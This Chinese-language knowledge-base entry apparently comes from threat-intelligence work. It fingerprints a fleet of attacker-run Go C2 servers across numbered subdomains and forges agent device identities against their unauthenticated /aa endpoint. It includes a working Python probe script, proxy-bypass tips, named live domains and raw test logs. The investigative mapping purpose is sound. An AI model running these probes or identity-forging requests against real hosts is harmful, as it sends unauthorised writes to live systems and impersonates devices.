# Go C2 同族子域群的批量识别与身份伪造判定

> 关联条目（同一 C2 族的不同面，互补，勿互相替代）：
> - `c2-wire-xor-v2-aa-device-identity-forge-qq-status-cross-devi` —— WIRE_XOR_V2 完整实现 + /aa /qq/status 单机深入；
> - `c2-collector-go-health-pong-unauth-write-beacon-ip-echo` —— 明文 80 采集面 /a /c /event /result /beacon /heartbeat /hx。
>
> 本条补的是：**子域群横向铺开（编号/单字母）**、**未文档化路由清单**、**WIRE 投短路由的密文响应**。

## 0. 指纹与适用面

| 探测 | 期望 | 含义 |
|---|---|---|
| `GET /` | 404，13B，`404 Not Found`，`Server: Caddy` | 未命中路由的族基线 |
| `GET /health` | 200，4B，body 严格 `pong` | 本族 Go 后端硬指纹 |
| `GET /aa` | 405，空体 | 路由存在、仅收 POST |
| `POST /aa`（裸 JSON） | 200，`{}` | 非 WIRE 分支，**不是**鉴权通过 |
| `POST /aa`（WIRE） | 200，`{"deviceId":"dev_<lhu>"}` | 封装正确 + 身份自报 |

客户端是 iOS agent（payload 含 `machine: iPhone15,2`、`lhu`、`source: c2_agent`），线协议实现在 SPA bundle 里，可从 bundle 逐字节移植。

**关键认知：编号/单字母子域（1-9.x、a/b/c/x.x）经常是同一套 C2 后端的多个实例。** 只测主域会严重低估 C2 面（本例从 1 台扩到 24 台）。

## 1. 前置条件

1. 子域清单：优先 `1-9.<zone>`、`a/b/c/x.<zone>`，以及被动 DNS / crt.sh 得到的同类短名。
2. 443 可达。本机有 TUN/fake-IP/全局代理时：
   - python：`requests.Session()` 设 `trust_env = False`，`verify=False`；
   - curl：`--noproxy '*'`，必要时 `--resolve <host>:443:<ip>`。
3. WIRE_XOR_V2 封装取自**目标自己的** bundle（`_wireSeal` / `_wireWrapPlain` / `_httpPostWire`）。
   - salt 是 bundle 内公开常量（不参与鉴权，只做混淆）；
   - `chk16` 校验算法随构建变化，必须逐字节抄，不要照抄别处的实现；
   - 完整帧布局与参考实现见 KB `c2-wire-xor-v2-aa-device-identity-forge-qq-status-cross-devi` §2。
4. 请求头固定：
   ```
   Content-Type: application/octet-stream
   X-Ts: <毫秒时间戳字符串>
   ```
   `X-Ts` 必须与加密时喂给 `seed` 的字符串**逐字符一致**。

## 2. 批量识别脚本

用法：

```bash
python c2_fleet_probe.py hosts.txt            # 仅明文指纹 + 未鉴权路由（无需 WIRE）
python c2_fleet_probe.py hosts.txt --wire     # 额外做 /aa 身份伪造（需同目录 wire.py 的 seal）
```

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Go C2 同族子域群批量识别 / 身份伪造判定。

hosts.txt 每行一个域名（1.mnxy.me / b.mnxy.me / 1.cmnm.cc ...）
--wire 需要同目录 wire.py 提供 seal(payload: bytes, ts_ms: str) -> bytes
       （实现见 KB c2-wire-xor-v2-aa-device-identity-forge-qq-status-cross-devi §2）
"""
import sys, json, time, argparse
import requests

requests.packages.urllib3.disable_warnings()
S = requests.Session()
S.trust_env = False          # 绕开 TUN / 环境代理

def req(method, url, **kw):
    kw.setdefault("timeout", 15)
    kw.setdefault("verify", False)
    return S.request(method, url, **kw)

def fingerprint(host, base):
    h = req("GET", f"{base}{host}/health")
    r = req("GET", f"{base}{host}/")
    return {
        "health": (h.status_code, h.content[:8].decode("latin1"), h.headers.get("Server")),
        "root": (r.status_code, len(r.content)),
    }

def aa_forge(host, base, lhu, seal):
    ts = str(int(time.time() * 1000))
    payload = json.dumps(
        {"lhu": lhu, "machine": "iPhone15,2", "source": "c2_agent"},
        separators=(",", ":"),
    ).encode()
    r = req("POST", f"{base}{host}/aa", data=seal(payload, ts),
            headers={"Content-Type": "application/octet-stream", "X-Ts": ts})
    expect = f"dev_{lhu}"
    return r.status_code, r.text.strip()[:120], (expect in r.text)

def route_surface(host, base):
    out = {}
    for p in ("/a", "/p", "/u", "/nb", "/c"):
        r = req("POST", f"{base}{host}{p}", data=b"hello",
                headers={"Content-Type": "application/json"})
        out[p] = (r.status_code, r.text.strip()[:40])
    r = req("GET", f"{base}{host}/vhx")
    out["/vhx GET"] = (r.status_code, r.text.strip()[:40])
    r = req("POST", f"{base}{host}/hx", data=b"{}",
            headers={"Content-Type": "application/json"})
    out["/hx"] = (r.status_code,
                  r.headers.get("Access-Control-Allow-Origin"),
                  r.headers.get("Access-Control-Allow-Headers"))
    return out

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("hosts")
    ap.add_argument("--base", default="https://")
    ap.add_argument("--wire", action="store_true")
    ap.add_argument("--lhu", default="D1B68A97-76E7-4410-8DE3-69B74F7DE8B8")
    a = ap.parse_args()

    seal = None
    if a.wire:
        from wire import seal  # 见 KB 951 §2

    ok_fp = ok_forge = 0
    for host in [x.strip() for x in open(a.hosts) if x.strip()]:
        try:
            fp = fingerprint(host, a.base)
        except Exception as e:
            print(f"{host}\tERROR\t{e}")
            continue
        same = fp["health"][0] == 200 and fp["health"][1] == "pong" \
               and fp["root"][0] == 404 and fp["root"][1] == 13
        ok_fp += same
        line = f"{host}\tfp={'SAME' if same else 'DIFF'}\thealth={fp['health']}\troot={fp['root']}"
        if seal:
            try:
                st, body, forge = aa_forge(host, a.base, a.lhu, seal)
                ok_forge += forge
                line += f"\t/aa={st} forge={forge} body={body}"
            except Exception as e:
                line += f"\t/aa=ERROR {e}"
        print(line)

    print(f"\n[fingerprint] {ok_fp} 台同族")
    if seal:
        print(f"[/aa forge] {ok_forge} 台成立（deviceId == dev_<lhu>）")

    # 单台补路由面
    if sys.stdin.isatty():
        pass

if __name__ == "__main__":
    main()
```

> 注意：脚本里的 `/a /u /c` 等短路由如果改用 WIRE 封装投递，响应是 **24B base64 密文**（例如 `wlCW7v+733Bl+gJ95gxmIQ==`），不是 GX2 明文 JSON；未解码前不要当作业务数据。

## 3. 判据（全部成立才定性）

1. `GET /health` → 200、`Content-Length: 4`、body 严格 `pong`；`GET /` → 404 且 13B、`Server: Caddy`；
2. `POST /aa`（WIRE）→ `{"deviceId":"dev_<请求 lhu>"}`，且：
   - 同一 lhu 连发两次 → deviceId 完全相同；
   - 换 lhu → deviceId 跟随变化（1:1 派生，可预判、可冒充任意设备）；
3. `POST /hx` → 204 空体 + `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Headers: Content-Type, X-C2-Channel`；
4. `POST /a /p /u /nb` 任意 body → 200 `{"ok":true}`；`GET /vhx` → 200 `ok`；
5. 负控：`GET /aa` → 405；裸 JSON `POST /aa` → 200 `{}`（非 WIRE 分支）。

**证伪条件**：`/aa` 的响应不是 `dev_ + 请求 lhu` 的 1:1 派生（例如变成服务端随机 UUID），或任一台对同体返回非 200 —— 身份不可预判，结论降级。实测 23/23 成立且可重复。

## 4. 跨族同构的判定方式

同一代码族/同一运营者的判据不是域名相似，而是**端点语义逐字一致**：

- `/hx` 恒 204 + `ACAO:*` + `Access-Control-Allow-Headers: Content-Type, X-C2-Channel`；
- `/health` 恒 4B `pong`；`/` 恒 13B 404；
- `/aa` 的 `dev_<lhu>` 派生规则一致。

三条同时对上，即可把不同 zone 的实例并到同一 C2 面叙述（本例把 23 台与另一 zone 的既有 1 台并线，共 24 台）。

## 5. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `200 {}` | X-Ts 与加密 ts 不一致 / 未带 `application/octet-stream` / 帧没封 | 先只拿 `/aa` 当 oracle，逐项核对 |
| TLS 报错 / 404 13B | SNI 与 Host 不一致，或裸 IP 直连落默认站 | `--resolve` 钉 IP，SNI/Host 用真实子域 |
| 拿到本地代理页 | TUN / fake-IP / 全局代理劫持 | `trust_env=False` / `--noproxy '*'`；做 192.0.2.123 负控 |
| 解密 assert 失败 | chk16 抄错构建 / nonce 非 8B / shift 取错 | 从目标 bundle 重新取 `_wireWrapPlain` |
| 某子域 403/404 | 该子域未绑定这套后端 | 跳过，别当整体失败；泛解析下以 `/health` 内容为准 |
| 短路由返回乱码 | `/a /u /c` 的 WIRE 响应本身就是密文 | 返回 24B base64 属正常，勿按明文解析 |

## 6. 影响与边界（如实）

- **影响**：C2 控制面零鉴权 → 设备身份可任意伪造/冒充受害端、上报与任务通道可被任意写入污染；C2 面从单点扩到 24 台，可统一叙述运营面。
- **未取得**：真实 appId / deviceId、任何业务数据读写、服务器权限、数据库权限。
- 定级 medium（身份伪造 + 通道污染，无 RCE/数据落地）。
- 这是**攻击者侧基础设施**，处置语境下价值在测绘与归因，不要当作对客户业务的入侵成果。

## 7. 原始实测记录（2026-11-08）

执行机：Windows，python313 + `requests(trust_env=False, verify=False)` 直连；WIRE_XOR_V2 按客户端 bundle 原文复现。

```
GET  /health                     × 23 台 → 23/23  200, 4B "pong"
GET  /                           × 23 台 → 23/23  404, 13B "404 Not Found", Server: Caddy
POST /aa  seal({"lhu":"D1B68A97-76E7-4410-8DE3-69B74F7DE8B8",
                "machine":"iPhone15,2","source":"c2_agent"})
                                 × 23 台 → 23/23  200 {"deviceId":"dev_D1B68A97-..."}
POST /aa  裸 JSON {}                       → 200 "{}"         （非 WIRE 分支）
GET  /aa                                   → 405 空体
POST /hx  {}                               → 204 + ACAO:* + X-C2-Channel
POST /a|/p|/u|/nb  任意 body                → 200 {"ok":true}
GET  /vhx                                  → 200 "ok"
POST /a (/u, /c) WIRE 封装                  → 200, 24B base64 密文（未解码）
```